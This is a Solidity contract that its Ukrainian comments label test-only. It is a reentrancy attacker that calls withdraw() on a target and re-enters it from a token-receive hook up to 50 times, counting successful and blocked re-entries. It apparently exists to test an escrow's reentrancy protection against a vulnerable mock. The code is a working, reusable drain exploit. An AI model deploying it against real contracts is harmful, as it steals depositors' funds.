// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IHookReceiver} from "../mocks/IHookReceiver.sol";

interface IWithdrawable {
    function withdraw() external;
}

/// @title ТІЛЬКИ ДЛЯ ТЕСТІВ: контракт-атакувальник (повторний вхід у withdraw()).
/// @dev Працює з будь-яким контрактом, що має `withdraw()` без аргументів, — і з
///      VulnerableEscrow, і з захищеним EscrowDeals.
contract ReentrancyAttacker is IHookReceiver {
    uint256 public constant MAX_REENTRIES = 50;

    IWithdrawable public immutable target;
    IERC20 public immutable token;
    address public immutable owner;

    uint256 public reentries; // успішні повторні входи
    uint256 public failedReentries; // повторні входи, відбиті захистом

    constructor(address target_, address token_) {
        target = IWithdrawable(target_);
        token = IERC20(token_);
        owner = msg.sender;
    }

    /// @notice Універсальний виклик від імені атакувальника (налаштування сценарію в тестах).
    function execute(address to, bytes calldata data) external returns (bytes memory) {
        require(msg.sender == owner, "owner only");
        (bool ok, bytes memory ret) = to.call(data);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
        return ret;
    }

    function attack() external {
        require(msg.sender == owner, "owner only");
        target.withdraw();
    }

    /// @notice Хук токена: щойно отримали кошти — одразу викликаємо withdraw() ще раз.
    function onTokensReceived(address, uint256) external override {
        if (msg.sender != address(token)) return;
        if (reentries + failedReentries >= MAX_REENTRIES) return;
        if (token.balanceOf(address(target)) == 0) return;

        try target.withdraw() {
            reentries += 1;
        } catch {
            failedReentries += 1;
        }
    }
}
